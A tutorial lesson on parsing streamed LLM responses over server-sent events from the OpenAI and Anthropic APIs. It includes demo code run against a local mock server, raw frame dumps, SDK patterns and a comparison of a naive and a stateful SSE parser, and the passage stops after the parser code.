<p>Think of a normal (non-streaming) LLM request like mailing a <strong>sealed paper letter</strong>: the model writes all five paragraphs, seals the envelope, and hands your backend one complete <code>application/json</code> body. Flipping <code>stream: true</code> changes the delivery contract into a <strong>conveyor belt of numbered small envelopes</strong>: the HTTP response starts immediately with status <code>200</code> and header <code>Content-Type: text/event-stream</code>, and the provider pushes tiny frames separated by blank lines (<code>&#92;n&#92;n</code>) as each token is generated.</p>
<p>Before writing a single line of parsing code, notice two crucial details in the outgoing request:</p>
<ul>
  <li><strong>OpenAI Chat Completions (<code>POST /v1/chat/completions</code>):</strong> Set <code>stream: true</code>. If you also want token counts (<code>prompt_tokens</code>, <code>completion_tokens</code>) to log real billing, you <strong>must</strong> also pass <code>stream_options: { include_usage: true }</code> — otherwise OpenAI omits <code>usage</code> completely from every chunk.</li>
  <li><strong>Anthropic Messages (<code>POST /v1/messages</code>):</strong> Set <code>stream: true</code> alongside the mandatory <code>max_tokens</code> field (<a href="/courses/llm-apps/learn?lessonSlug=llm-0-1-goi-api-dau-tien">Lesson 0.1</a>). Anthropic always includes token usage across two separate lifecycle events: <code>input_tokens</code> at the very start (<code>message_start</code>) and <code>output_tokens</code> near the end (<code>message_delta</code>).</li>
</ul>

<div class="callout ok"><p>↪ Already covered in <a href="/courses/api-design/learn?lessonSlug=api-10-3-realtime">API &amp; System Design 10.4 — Real-time APIs: polling, SSE or WebSocket</a>: generic SSE wire framing (<code>id:</code>, <code>event:</code>, <code>data:</code>, blank-line frame delimiter, comment lines like <code>: ping</code>). Here we focus strictly on the <strong>two LLM streaming dialects</strong> — how OpenAI and Anthropic pack text deltas, tool-call JSON fragments, stop reasons, and token usage inside SSE frames, and how to parse and reassemble them without losing data.</p></div>

<p>Trace the complete lifecycle of one streamed answer from request to final receipt:</p>
<div class="lz-flow">
  <div class="lz-step"><span class="lz-k">Step 1 · Request</span><span class="lz-t">Send stream: true</span><span class="lz-d">Backend sends <code>POST</code> with <code>stream: true</code> (plus <code>stream_options: { include_usage: true }</code> on OpenAI, or <code>max_tokens</code> on Anthropic).</span></div>
  <div class="lz-step"><span class="lz-k">Step 2 · Handshake</span><span class="lz-t">HTTP 200 text/event-stream</span><span class="lz-d">Provider replies immediately with headers and opens the stream: OpenAI sends a role chunk; Anthropic sends <code>message_start</code> (with <code>input_tokens</code>) + <code>content_block_start</code>.</span></div>
  <div class="lz-step"><span class="lz-k">Step 3 · Deltas</span><span class="lz-t">Incremental pieces arrive</span><span class="lz-d">Each frame carries only the <em>new fragment</em> (delta), not the full text so far: <code>choices[0].delta.content</code> (OpenAI) or <code>delta.text</code> / <code>delta.partial_json</code> (Anthropic). Heartbeat <code>ping</code> frames may appear in between.</span></div>
  <div class="lz-step"><span class="lz-k">Step 4 · Terminal</span><span class="lz-t">Stop reason + Usage + Close</span><span class="lz-d">OpenAI emits <code>finish_reason</code>, then an optional <code>choices: []</code> usage chunk, then literal <code>data: [DONE]</code>. Anthropic emits <code>content_block_stop</code> → <code>message_delta</code> (<code>stop_reason</code> + <code>output_tokens</code>) → <code>message_stop</code>.</span></div>
</div>

<p>Keep this side-by-side protocol cheat sheet open whenever you integrate or debug a new LLM gateway:</p>
<table>
  <thead>
    <tr><th>Detail</th><th>OpenAI Chat Completions</th><th>Anthropic Messages</th></tr>
  </thead>
  <tbody>
    <tr><td>Endpoint</td><td><code>POST /v1/chat/completions</code></td><td><code>POST /v1/messages</code></td></tr>
    <tr><td>Request flags</td><td><code>stream: true</code> (+ <code>stream_options: { include_usage: true }</code>)</td><td><code>stream: true</code> + required <code>max_tokens</code></td></tr>
    <tr><td>SSE <code>event:</code> line</td><td>None — every frame is just <code>data: ...</code> (mid-stream errors arrive in JSON as <code>data: {"error":{...}}</code>)</td><td>Explicit state machine: <code>message_start</code>, <code>content_block_start</code>, <code>content_block_delta</code>, <code>ping</code>, <code>content_block_stop</code>, <code>message_delta</code>, <code>message_stop</code>, plus <code>error</code> (for mid-stream failures like <code>overloaded_error</code>)</td></tr>
    <tr><td>Text delta path</td><td><code>chunk.choices[0]?.delta?.content</code></td><td><code>ev.delta.text</code> when <code>ev.type === 'content_block_delta'</code> &amp;&amp; <code>ev.delta.type === 'text_delta'</code></td></tr>
    <tr><td>Tool argument delta</td><td>Each item <code>tc</code> in <code>chunk.choices[0]?.delta?.tool_calls</code>: group by <strong><code>tc.index</code></strong> (not array position!), read <code>tc.id</code> &amp; <code>tc.function?.name</code> from the first chunk of that <code>tc.index</code>, then concatenate <code>tc.function?.arguments</code></td><td><code>content_block_start</code> provides <code>ev.index</code>, <code>id</code>, and <code>name</code>; then concatenate <code>ev.delta.partial_json</code> (<code>input_json_delta</code>) by <code>ev.index</code></td></tr>
    <tr><td>Stop reason</td><td><code>chunk.choices[0]?.finish_reason</code> (<code>stop</code>, <code>length</code>, <code>tool_calls</code>, <code>content_filter</code>)</td><td><code>ev.delta.stop_reason</code> inside <code>message_delta</code> (<code>end_turn</code>, <code>max_tokens</code>, <code>stop_sequence</code>, <code>tool_use</code>)</td></tr>
    <tr><td>Token usage</td><td>Only if <code>include_usage: true</code> → final chunk with <code>choices: []</code> &amp; <code>chunk.usage</code></td><td>Split across two events: <code>message_start.message.usage.input_tokens</code> + <code>message_delta.usage.output_tokens</code></td></tr>
    <tr><td>End-of-stream marker</td><td>Literal non-JSON sentinel <code>data: [DONE]</code></td><td>JSON event <code>event: message_stop</code> (<code>{"type":"message_stop"}</code>)</td></tr>
  </tbody>
</table>

<h4>Demo 1 — X-ray the exact raw SSE wire frames of both APIs</h4>
<p><em>Note on all demos in this lesson:</em> every LLM call below runs locally against our deterministic <strong>mock LLM server</strong> (<code>cong-cu/llm-gia.mjs</code>) using Node 22+ and the official <code>openai</code> (v5.23.2) and <code>@anthropic-ai/sdk</code> (v1.15.0) packages. Real model wording and tokenizers (Vietnamese diacritics typically take more tokens than the mock server's <code>chars / 4</code> estimate) will differ, but the HTTP/SSE wire format and parsing rules are identical to production — on your own machine, point <code>baseURL</code> at your real provider and load keys from <code>process.env</code>. All outputs below come from real runs on the authoring machine (macOS arm64, Node v26.8.1). (If you write demos in <code>.ts</code>, Node runs erasable TypeScript natively from Node 22.18 / 23.6; older Node 22 releases need <code>--experimental-strip-types</code>.)</p>
<p>Run <code>chay/llm-3-2-stream-api/01-soi-raw-sse-hai-api.mjs</code> using raw <code>fetch</code> to see every single frame arriving over the network before any SDK hides it:</p>
<pre><code class="language-javascript">// chay/llm-3-2-stream-api/01-soi-raw-sse-hai-api.mjs
// Demo 1: Inspect the exact raw HTTP headers and SSE wire frames returned when stream: true
// on both OpenAI Chat Completions (/v1/chat/completions) and Anthropic Messages (/v1/messages).
import { batLlmGia } from '../../cong-cu/llm-gia.mjs';

const timer = setTimeout(() =&gt; process.exit(1), 15000);
timer.unref();

const srv = await batLlmGia({
  port: 18931,
  kichBan: {
    treMs: 5,
    traLoi: () =&gt; 'Phòng B201 trống sáng thứ Hai.',
  },
});

async function dumpRawStream(label, url, headers, body) {
  const res = await fetch(url, {
    method: 'POST',
    headers: { 'content-type': 'application/json', ...headers },
    body: JSON.stringify(body),
  });
  const rawText = await res.text();
  const frames = rawText.trim().split('&#92;n&#92;n');

  console.log(&#96;=== &#36;{label} ===&#96;);
  console.log(&#96;HTTP &#36;{res.status} | content-type: &#36;{res.headers.get('content-type')} | frames: &#36;{frames.length}&#96;);
  frames.forEach((frame, idx) =&gt; {
    const compact = frame.replace(/&#92;n/g, ' | ');
    console.log(&#96;  [&#36;{String(idx + 1).padStart(2, '0')}] &#36;{compact}&#96;);
  });
  console.log('');
}

try {
  await dumpRawStream(
    'OPENAI CHAT COMPLETIONS (stream: true + include_usage: true)',
    &#96;&#36;{srv.baseURLOpenAI}/chat/completions&#96;,
    { authorization: 'Bearer sk-demo' },
    {
      model: 'MODEL_CHAT',
      stream: true,
      stream_options: { include_usage: true },
      messages: [{ role: 'user', content: 'Phòng B201 sáng thứ Hai thế nào?' }],
    }
  );

  await dumpRawStream(
    'ANTHROPIC MESSAGES (stream: true)',
    &#96;&#36;{srv.baseURLAnthropic}/v1/messages&#96;,
    { 'x-api-key': 'sk-demo', 'anthropic-version': '2023-06-01' },
    {
      model: 'MODEL_CHAT',
      max_tokens: 120,
      stream: true,
      messages: [{ role: 'user', content: 'Phòng B201 sáng thứ Hai thế nào?' }],
    }
  );
} finally {
  await srv.dong();
}</code></pre>
<div class="out">=== OPENAI CHAT COMPLETIONS (stream: true + include_usage: true) ===
HTTP 200 | content-type: text/event-stream | frames: 10
  [01] data: {"id":"chatcmpl-gia-1","object":"chat.completion.chunk","created":1796187919,"model":"MODEL_CHAT","choices":[{"index":0,"delta":{"role":"assistant","content":""},"finish_reason":null}]}
  [02] data: {"id":"chatcmpl-gia-1","object":"chat.completion.chunk","created":1796187919,"model":"MODEL_CHAT","choices":[{"index":0,"delta":{"content":"Phòng "},"finish_reason":null}]}
  [03] data: {"id":"chatcmpl-gia-1","object":"chat.completion.chunk","created":1796187919,"model":"MODEL_CHAT","choices":[{"index":0,"delta":{"content":"B201 "},"finish_reason":null}]}
  [04] data: {"id":"chatcmpl-gia-1","object":"chat.completion.chunk","created":1796187919,"model":"MODEL_CHAT","choices":[{"index":0,"delta":{"content":"trống "},"finish_reason":null}]}
  [05] data: {"id":"chatcmpl-gia-1","object":"chat.completion.chunk","created":1796187919,"model":"MODEL_CHAT","choices":[{"index":0,"delta":{"content":"sáng "},"finish_reason":null}]}
  [06] data: {"id":"chatcmpl-gia-1","object":"chat.completion.chunk","created":1796187919,"model":"MODEL_CHAT","choices":[{"index":0,"delta":{"content":"thứ "},"finish_reason":null}]}
  [07] data: {"id":"chatcmpl-gia-1","object":"chat.completion.chunk","created":1796187919,"model":"MODEL_CHAT","choices":[{"index":0,"delta":{"content":"Hai."},"finish_reason":null}]}
  [08] data: {"id":"chatcmpl-gia-1","object":"chat.completion.chunk","created":1796187919,"model":"MODEL_CHAT","choices":[{"index":0,"delta":{},"finish_reason":"stop"}]}
  [09] data: {"id":"chatcmpl-gia-1","object":"chat.completion.chunk","created":1796187919,"model":"MODEL_CHAT","choices":[],"usage":{"prompt_tokens":8,"completion_tokens":8,"total_tokens":16}}
  [10] data: [DONE]

=== ANTHROPIC MESSAGES (stream: true) ===
HTTP 200 | content-type: text/event-stream | frames: 12
  [01] event: message_start | data: {"type":"message_start","message":{"id":"msg_gia-2","type":"message","role":"assistant","model":"MODEL_CHAT","content":[],"stop_reason":null,"stop_sequence":null,"usage":{"input_tokens":8,"output_tokens":1}}}
  [02] event: content_block_start | data: {"type":"content_block_start","index":0,"content_block":{"type":"text","text":""}}
  [03] event: ping | data: {"type":"ping"}
  [04] event: content_block_delta | data: {"type":"content_block_delta","index":0,"delta":{"type":"text_delta","text":"Phòng "}}
  [05] event: content_block_delta | data: {"type":"content_block_delta","index":0,"delta":{"type":"text_delta","text":"B201 "}}
  [06] event: content_block_delta | data: {"type":"content_block_delta","index":0,"delta":{"type":"text_delta","text":"trống "}}
  [07] event: content_block_delta | data: {"type":"content_block_delta","index":0,"delta":{"type":"text_delta","text":"sáng "}}
  [08] event: content_block_delta | data: {"type":"content_block_delta","index":0,"delta":{"type":"text_delta","text":"thứ "}}
  [09] event: content_block_delta | data: {"type":"content_block_delta","index":0,"delta":{"type":"text_delta","text":"Hai."}}
  [10] event: content_block_stop | data: {"type":"content_block_stop","index":0}
  [11] event: message_delta | data: {"type":"message_delta","delta":{"stop_reason":"end_turn","stop_sequence":null},"usage":{"output_tokens":8}}
  [12] event: message_stop | data: {"type":"message_stop"}</div>

<p>Look closely at frames <code>[08]</code>, <code>[09]</code>, and <code>[10]</code> of OpenAI, and frames <code>[01]</code>, <code>[03]</code>, <code>[11]</code> of Anthropic. Seeing them side by side immediately explains three bugs that trip up almost every beginner on their first AI project (such as building LabFlow Assistant for SWP391):</p>
<div class="pitfall co-tieu-de"><p><strong>Trap — Calling <code>JSON.parse()</code> on <code>[DONE]</code> or indexing <code>chunk.choices[0].delta</code> without optional chaining.</strong> In OpenAI's stream, frame <code>[09]</code> (the usage chunk) has <code>"choices": []</code> (an empty array!) so <code>chunk.choices[0].delta</code> throws <code>TypeError: Cannot read properties of undefined</code>, and frame <code>[10]</code> is the literal string <code>[DONE]</code> — NOT valid JSON! Always check <code>if (payload === '[DONE]')</code> before <code>JSON.parse()</code>, and always use <code>chunk.choices[0]?.delta?.content</code>. Notice also that Demo 1 used <code>await res.text()</code> ONLY to print all frames after the stream ended for inspection; in real apps you NEVER call <code>res.text()</code> on a stream because that buffers the entire answer and destroys streaming UX!</p></div>

<h3>2. Reading chunks with official SDKs (OpenAI &amp; Anthropic)</h3>
<p>In <a href="/courses/llm-apps/learn?lessonSlug=llm-1-4-sdk-vs-http">Lesson 1.4</a>, you compared official SDKs against raw HTTP. For streaming, official SDKs save you from writing an SSE parser by turning the HTTP stream directly into a JavaScript <strong>async iterable</strong> (<code>for await (const item of stream)</code>) — and giving you typed objects for every chunk.</p>
<p>Both SDKs offer two ergonomics you should know:</p>
<ul>
  <li><strong>OpenAI SDK (<code>openai</code> v5.23.2):</strong> <code>await oa.chat.completions.create({ ..., stream: true, stream_options: { include_usage: true } })</code> yields each <code>ChatCompletionChunk</code> in a <code>for await</code> loop. (The SDK also provides a higher-level <code>oa.chat.completions.stream(...)</code> event emitter with <code>.finalChatCompletion()</code> if you prefer callbacks.)</li>
  <li><strong>Anthropic SDK (<code>@anthropic-ai/sdk</code> v1.15.0):</strong>
    <ul>
      <li><em>Low-level:</em> <code>await an.messages.create({ ..., stream: true })</code> lets you <code>for await (const ev of stream)</code> over every <code>MessageStreamEvent</code> (<code>message_start</code>, <code>content_block_delta</code>, <code>message_delta</code>, <code>message_stop</code>). Notice an important SDK convenience you will witness in Demo 2: the SDK filters out raw <code>ping</code> heartbeat events automatically before yielding to your loop!</li>
      <li><em>High-level:</em> <code>an.messages.stream({ ... })</code> returns a <code>MessageStream</code> helper where you attach <code>.on('text', (delta) =&gt; ...)</code> for instant live output and <code>await stream.finalMessage()</code> to receive the complete reassembled <code>Message</code> object (including merged <code>input_tokens</code> and <code>output_tokens</code>).</li>
    </ul>
  </li>
</ul>

<h4>Demo 2 — Compare all three SDK reading patterns on the same LabFlow answer</h4>
<p>Run <code>chay/llm-3-2-stream-api/02-doc-stream-bang-sdk.mjs</code> to see (1A) OpenAI forgetting <code>include_usage</code>, (1B) OpenAI with <code>include_usage: true</code>, (2) Anthropic low-level <code>for await</code>, and (3) Anthropic high-level <code>messages.stream()</code> + <code>finalMessage()</code>:</p>
<pre><code class="language-javascript">// chay/llm-3-2-stream-api/02-doc-stream-bang-sdk.mjs
// Demo 2: Consume streamed LLM responses using official SDKs:
//   (1) openai SDK: for await over ChatCompletionChunk (with vs without include_usage)
//   (2) @anthropic-ai/sdk low-level: for await over raw MessageStreamEvent
//   (3) @anthropic-ai/sdk high-level: messages.stream() + .on('text') + finalMessage()
import OpenAI from 'openai';
import Anthropic from '@anthropic-ai/sdk';
import { batLlmGia } from '../../cong-cu/llm-gia.mjs';

const timer = setTimeout(() =&gt; process.exit(1), 15000);
timer.unref();

const REPLY = 'Phòng B201 hỗ trợ 30 sinh viên và có sẵn 15 bộ kit ESP32.';

const srv = await batLlmGia({
  port: 18932,
  kichBan: {
    treMs: 5,
    traLoi: () =&gt; REPLY,
  },
});

const oa = new OpenAI({ baseURL: srv.baseURLOpenAI, apiKey: 'sk-demo', maxRetries: 0 });
const an = new Anthropic({ baseURL: srv.baseURLAnthropic, apiKey: 'sk-demo', maxRetries: 0 });

try {
  // 1A. OpenAI WITHOUT stream_options.include_usage (common pitfall!)
  let oaNoUsageText = '';
  let oaNoUsageSeen = null;
  const s1a = await oa.chat.completions.create({
    model: 'MODEL_CHAT',
    stream: true,
    messages: [{ role: 'user', content: 'Thông tin phòng B201?' }],
  });
  for await (const chunk of s1a) {
    oaNoUsageText += chunk.choices[0]?.delta?.content ?? '';
    if (chunk.usage) oaNoUsageSeen = chunk.usage;
  }
  console.log('1A. OpenAI (KHONG include_usage):');
  console.log(&#96;    text="&#36;{oaNoUsageText}" | usage=&#36;{JSON.stringify(oaNoUsageSeen)}&#96;);

  // 1B. OpenAI WITH stream_options: { include_usage: true }
  let oaText = '';
  let oaChunks = 0;
  let oaFinish = null;
  let oaUsage = null;
  const s1b = await oa.chat.completions.create({
    model: 'MODEL_CHAT',
    stream: true,
    stream_options: { include_usage: true },
    messages: [{ role: 'user', content: 'Thông tin phòng B201?' }],
  });
  for await (const chunk of s1b) {
    const choice = chunk.choices[0]; // Note: undefined on the final usage-only chunk!
    if (choice?.delta?.content) {
      oaText += choice.delta.content;
      oaChunks++;
    }
    if (choice?.finish_reason) oaFinish = choice.finish_reason;
    if (chunk.usage) oaUsage = chunk.usage;
  }
  console.log('1B. OpenAI (CO include_usage: true):');
  console.log(
    &#96;    textChunks=&#36;{oaChunks} | finish_reason=&#36;{oaFinish} | usage(in/out/total)=&#36;{oaUsage?.prompt_tokens}/&#36;{oaUsage?.completion_tokens}/&#36;{oaUsage?.total_tokens}&#96;
  );
  console.log(&#96;    text="&#36;{oaText}"&#96;);

  // 2. Anthropic low-level event stream: messages.create({ stream: true })
  let anLowText = '';
  let anInputTokens = 0;
  let anOutputTokens = 0;
  let anStopReason = null;
  const eventTypes = [];
  const s2 = await an.messages.create({
    model: 'MODEL_CHAT',
    max_tokens: 120,
    stream: true,
    messages: [{ role: 'user', content: 'Thông tin phòng B201?' }],
  });
  for await (const ev of s2) {
    eventTypes.push(ev.type);
    if (ev.type === 'message_start') {
      anInputTokens = ev.message.usage.input_tokens;
    } else if (ev.type === 'content_block_delta' &amp;&amp; ev.delta.type === 'text_delta') {
      anLowText += ev.delta.text;
    } else if (ev.type === 'message_delta') {
      anStopReason = ev.delta.stop_reason;
      anOutputTokens = ev.usage.output_tokens;
    }
  }
  console.log('2.  Anthropic low-level (messages.create({ stream: true })):');
  console.log(&#96;    events(&#36;{eventTypes.length}): &#36;{[...new Set(eventTypes)].join(' -&gt; ')}&#96;);
  console.log(
    &#96;    stop_reason=&#36;{anStopReason} | usage(in/out)=&#36;{anInputTokens}/&#36;{anOutputTokens} | matchOpenAI=&#36;{anLowText === oaText}&#96;
  );

  // 3. Anthropic high-level helper: messages.stream() + .on('text') + finalMessage()
  let liveDeltaCount = 0;
  const s3 = an.messages.stream({
    model: 'MODEL_CHAT',
    max_tokens: 120,
    messages: [{ role: 'user', content: 'Thông tin phòng B201?' }],
  });
  s3.on('text', () =&gt; {
    liveDeltaCount++;
  });
  const finalMsg = await s3.finalMessage();
  const assembled = finalMsg.content
    .filter((b) =&gt; b.type === 'text')
    .map((b) =&gt; b.text)
    .join('');
  console.log('3.  Anthropic high-level (messages.stream() + finalMessage()):');
  console.log(
    &#96;    liveTextCallbacks=&#36;{liveDeltaCount} | stop_reason=&#36;{finalMsg.stop_reason} | usage(in/out)=&#36;{finalMsg.usage.input_tokens}/&#36;{finalMsg.usage.output_tokens}&#96;
  );
  console.log(&#96;    finalMessageText="&#36;{assembled}"&#96;);
} finally {
  await srv.dong();
}</code></pre>
<div class="out">1A. OpenAI (KHONG include_usage):
    text="Phòng B201 hỗ trợ 30 sinh viên và có sẵn 15 bộ kit ESP32." | usage=null
1B. OpenAI (CO include_usage: true):
    textChunks=14 | finish_reason=stop | usage(in/out/total)=6/15/21
    text="Phòng B201 hỗ trợ 30 sinh viên và có sẵn 15 bộ kit ESP32."
2.  Anthropic low-level (messages.create({ stream: true })):
    events(19): message_start -&gt; content_block_start -&gt; content_block_delta -&gt; content_block_stop -&gt; message_delta -&gt; message_stop
    stop_reason=end_turn | usage(in/out)=6/15 | matchOpenAI=true
3.  Anthropic high-level (messages.stream() + finalMessage()):
    liveTextCallbacks=14 | stop_reason=end_turn | usage(in/out)=6/15
    finalMessageText="Phòng B201 hỗ trợ 30 sinh viên và có sẵn 15 bộ kit ESP32."</div>

<p>Compare <code>1A</code> and <code>1B</code> — that single omitted option (<code>stream_options: { include_usage: true }</code>) turned <code>usage</code> from <code>6/15/21</code> into <code>null</code>! Also notice how in case <code>2</code>, the mock server sent a <code>ping</code> frame on the wire (as we saw in Demo 1), yet <code>@anthropic-ai/sdk</code> absorbed <code>ping</code> internally so the <code>for await</code> loop received exactly 19 clean lifecycle events.</p>

<div class="pitfall co-tieu-de"><p><strong>Trap — Losing half (or all) of your token billing when migrating from non-streaming to streaming.</strong> Two silent billing bugs show up right after a team adds streaming: (1) on OpenAI-compatible gateways, forgetting <code>stream_options: { include_usage: true }</code> leaves <code>usage</code> permanently <code>null</code>, so your daily cost ledger (<a href="/courses/llm-apps/learn?lessonSlug=llm-6-2-uoc-luong-chi-phi">Lesson 6.2</a>) records zero tokens while your provider invoice climbs; (2) on Anthropic low-level streams, reading only <code>message_delta.usage</code> captures <code>output_tokens</code> but misses <code>input_tokens</code>, which arrived earlier inside <code>message_start.message.usage</code>! Either merge both events explicitly or use <code>messages.stream()</code> + <code>finalMessage()</code>.</p></div>

<h3>3. Parsing raw SSE with fetch + ReadableStream — and the two chunk-boundary traps</h3>
<p>Even if you prefer official SDKs in your Express backend, you still need to understand how raw SSE parsing works over <code>fetch</code> + <code>ReadableStream</code>. Why? Three everyday situations: (1) you talk to a custom OpenAI-compatible gateway or edge runtime where you chose raw <code>fetch</code> (<a href="/courses/llm-apps/learn?lessonSlug=llm-1-4-sdk-vs-http">Lesson 1.4</a>); (2) you read your own backend's SSE stream from a React frontend using <code>fetch</code> (because the browser's built-in <code>EventSource</code> only supports <code>GET</code> and cannot send a <code>POST</code> JSON body or custom <code>Authorization</code> header — coming in <a href="/courses/llm-apps/learn?lessonSlug=llm-3-3-sse-web">Lesson 3.3</a> and <a href="/courses/llm-apps/learn?lessonSlug=llm-8-2-frontend-stream">Lesson 8.2</a>); and (3) when a gateway glitches in production, you must read raw bytes to diagnose it.</p>

<div class="callout ok"><p>↪ Already covered in <a href="/courses/nodejs/learn?lessonSlug=nodejs-3-3-stream">Node.js 3.3 — Streams: the 348 MB file experiment</a> (and <a href="/courses/networking-for-developers/learn?lessonSlug=netdev-9-1-polling-sse">Networking 9.1 — Polling, long polling &amp; SSE</a>): how streams deliver arbitrary byte chunks instead of whole files. Here we go deeper into the <strong>two chunk-boundary bugs</strong> that specifically break Vietnamese LLM SSE streams when developers write a naive <code>reader.read()</code> loop.</p></div>

<p>Imagine someone dictating a Vietnamese recipe over a choppy walkie-talkie that cuts off every 7 bytes. A single Vietnamese character with diacritics such as <code>ồ</code>, <code>ỗ</code>, or <code>ợ</code> takes <strong>3 bytes</strong> in UTF-8! TCP packets know nothing about UTF-8 characters or JSON braces — they slice the byte stream wherever the network buffer happens to fill:</p>
<ul>
  <li><strong>Trap A — Multi-byte UTF-8 character split across two chunks:</strong> If byte 1 of <code>ồ</code> arrives at the end of TCP chunk #4 and bytes 2–3 arrive at the start of TCP chunk #5, calling <code>decoder.decode(value)</code> <em>without</em> <code>{ stream: true }</code> tells <code>TextDecoder</code> to give up on the dangling byte immediately and replace it with the broken glyph (<code>U+FFFD</code>). Passing <code>decoder.decode(value, { stream: true })</code> instructs <code>TextDecoder</code> to hold those incomplete trailing bytes until the next chunk arrives!</li>
  <li><strong>Trap B — SSE frame / JSON object split across chunks (or bundled together):</strong> One <code>reader.read()</code> call might contain <em>half</em> of a <code>data: {...}</code> line, OR five complete SSE frames jammed into one buffer, OR Windows-style <code>&#92;r&#92;n&#92;r&#92;n</code> line endings instead of <code>&#92;n&#92;n</code>. Never call <code>JSON.parse()</code> directly on a raw network chunk — always append decoded text into a persistent <code>buffer</code> string, normalize <code>&#92;r&#92;n</code> → <code>&#92;n</code>, extract only complete frames ending in <code>&#92;n&#92;n</code>, and keep the unfinished tail in <code>buffer</code> for the next iteration.</li>
</ul>

<p>Every reliable SSE client — including the inside of both official SDKs — follows this exact four-layer pipeline:</p>
<div class="lz-stack">
  <div class="lz-layer"><span class="lz-k">Layer 1 · HTTP Check &amp; Raw Bytes</span><span class="lz-v">First check <code>if (!res.ok || !res.body)</code> (read the JSON error body and throw on <code>401</code>/<code>429</code>/<code>500</code>); only then call <code>res.body.getReader()</code>, which yields arbitrary <code>Uint8Array</code> TCP chunks.</span></div>
  <div class="lz-layer"><span class="lz-k">Layer 2 · UTF-8 Decoder</span><span class="lz-v"><code>new TextDecoder('utf-8').decode(value, { stream: true })</code> holds incomplete multi-byte UTF-8 sequences (like Vietnamese 3-byte letters) across chunk boundaries.</span></div>
  <div class="lz-layer"><span class="lz-k">Layer 3 · Frame Buffer</span><span class="lz-v">Appends into <code>buffer</code> (with a hard <code>maxBufferBytes</code> cap), normalizes <code>&#92;r&#92;n</code> → <code>&#92;n</code>, splits on <code>&#92;n&#92;n</code>, ignores <code>:</code> comments, joins multi-line <code>data:</code> fields, and preserves the trailing partial frame.</span></div>
  <div class="lz-layer"><span class="lz-k">Layer 4 · JSON &amp; Contract</span><span class="lz-v">Checks sentinel <code>[DONE]</code>, safely parses JSON inside <code>try/catch</code>, catches mid-stream SSE error frames (<code>frame.event === 'error' || parsed.error</code>), and emits normalized internal events (<code>text</code>, <code>tool_delta</code>, <code>usage</code>, <code>done</code>) to your app.</span></div>
</div>

<h4>Demo 3 — Stress-test a naive parser vs. a stateful SSE parser on 7-byte fragmented Vietnamese packets</h4>
<p>Run <code>chay/llm-3-2-stream-api/03-tu-viet-sse-parser-va-bay-cat-goi.mjs</code>. It builds a real <code>1648</code>-byte OpenAI SSE stream containing a Vietnamese LabFlow sentence with <code>&#92;r&#92;n&#92;r&#92;n</code> delimiters, deliberately slices it into brutal <strong>7-byte chunks</strong> (236 fragments!), and feeds the exact same stream to both parsers:</p>
<pre><code class="language-javascript">// chay/llm-3-2-stream-api/03-tu-viet-sse-parser-va-bay-cat-goi.mjs
// Demo 3: Prove the two classic raw-SSE parsing traps on Vietnamese text:
//   Trap A: TextDecoder.decode(chunk) WITHOUT { stream: true } corrupts multi-byte UTF-8 chars into U+FFFD
//   Trap B: Parsing each TCP chunk directly without a stateful frame buffer drops/breaks split JSON lines
// We deliberately slice a real OpenAI-format SSE stream into tiny 7-byte network chunks!

const VIET_REPLY = 'Phòng B201 hỗ trợ mượn bộ kit ESP32 để làm đồ án SWP391.';

// Build a valid OpenAI-compatible SSE payload using UTF-8 bytes
function buildSseBytes(text) {
  const words = text.match(/&#92;S+&#92;s*|&#92;s+/g) ?? [''];
  const lines = [];
  for (const w of words) {
    lines.push(
      &#96;data: &#36;{JSON.stringify({
        object: 'chat.completion.chunk',
        choices: [{ index: 0, delta: { content: w }, finish_reason: null }],
      })}&#92;r&#92;n&#92;r&#92;n&#96;
    );
  }
  lines.push(
    &#96;data: &#36;{JSON.stringify({
      object: 'chat.completion.chunk',
      choices: [{ index: 0, delta: {}, finish_reason: 'stop' }],
    })}&#92;r&#92;n&#92;r&#92;n&#96;
  );
  lines.push('data: [DONE]&#92;r&#92;n&#92;r&#92;n');
  return new TextEncoder().encode(lines.join(''));
}

// Simulate harsh network fragmentation: split raw bytes into fixed N-byte ReadableStream chunks
function makeFragmentedStream(allBytes, sliceSize) {
  let offset = 0;
  return new ReadableStream({
    pull(controller) {
      if (offset &gt;= allBytes.length) {
        controller.close();
        return;
      }
      controller.enqueue(allBytes.slice(offset, offset + sliceSize));
      offset += sliceSize;
    },
  });
}

// WRONG parser: no { stream: true } and no cross-chunk frame buffer
async function naiveParseSse(stream) {
  const reader = stream.getReader();
  const decoder = new TextDecoder('utf-8');
  let text = '';
  let parseErrors = 0;
  let corruptedUtf8 = 0;

  while (true) {
    const { done, value } = await reader.read();
    if (done) break;
    const raw = decoder.decode(value); // BUG 1: missing { stream: true }
    if (raw.includes('&#92;uFFFD')) corruptedUtf8++;
    for (const line of raw.split('&#92;n')) {
      // BUG 2: assumes every TCP chunk contains complete lines
      const trimmed = line.trim();
      if (!trimmed.startsWith('data:')) continue;
      const payload = trimmed.slice(5).trim();
      if (payload === '[DONE]') continue;
      try {
        const obj = JSON.parse(payload);
        text += obj.choices?.[0]?.delta?.content ?? '';
      } catch {
        parseErrors++;
      }
    }
  }
  return { text, parseErrors, corruptedUtf8 };
}

// RIGHT parser: stateful UTF-8 decoder + frame buffer supporting both &#92;n&#92;n and &#92;r&#92;n&#92;r&#92;n
async function* parseSseEvents(stream, { maxBufferBytes = 256 * 1024 } = {}) {
  const reader = stream.getReader();
  const decoder = new TextDecoder('utf-8');
  let buffer = '';

  try {
    while (true) {
      const { done, value } = await reader.read();
      if (done) {
        buffer += decoder.decode(); // flush any final decoder state
      } else {
        buffer += decoder.decode(value, { stream: true }); // keep incomplete multi-byte UTF-8 safely
      }

      if (buffer.length &gt; maxBufferBytes) {
        throw new Error(&#96;SSE buffer exceeded &#36;{maxBufferBytes} chars&#96;);
      }

      // Normalize CRLF -&gt; LF per WHATWG SSE spec so splitting frames is consistent
      buffer = buffer.replace(/&#92;r&#92;n/g, '&#92;n');

      let sepIdx;
      while ((sepIdx = buffer.indexOf('&#92;n&#92;n')) !== -1) {
        const rawFrame = buffer.slice(0, sepIdx);
        buffer = buffer.slice(sepIdx + 2);

        let eventName = 'message';
        const dataLines = [];
        for (const line of rawFrame.split('&#92;n')) {
          if (!line || line.startsWith(':')) continue; // ignore empty lines and SSE comments (: ping)
          const colon = line.indexOf(':');
          const field = colon === -1 ? line : line.slice(0, colon);
          let val = colon === -1 ? '' : line.slice(colon + 1);
          if (val.startsWith(' ')) val = val.slice(1); // strip single leading space per SSE spec
          if (field === 'event') eventName = val;
          else if (field === 'data') dataLines.push(val);
        }

        if (dataLines.length &gt; 0) {
          yield { event: eventName, data: dataLines.join('&#92;n') };
        }
      }

      if (done) break;
    }
  } finally {
    reader.releaseLock();
  }
}

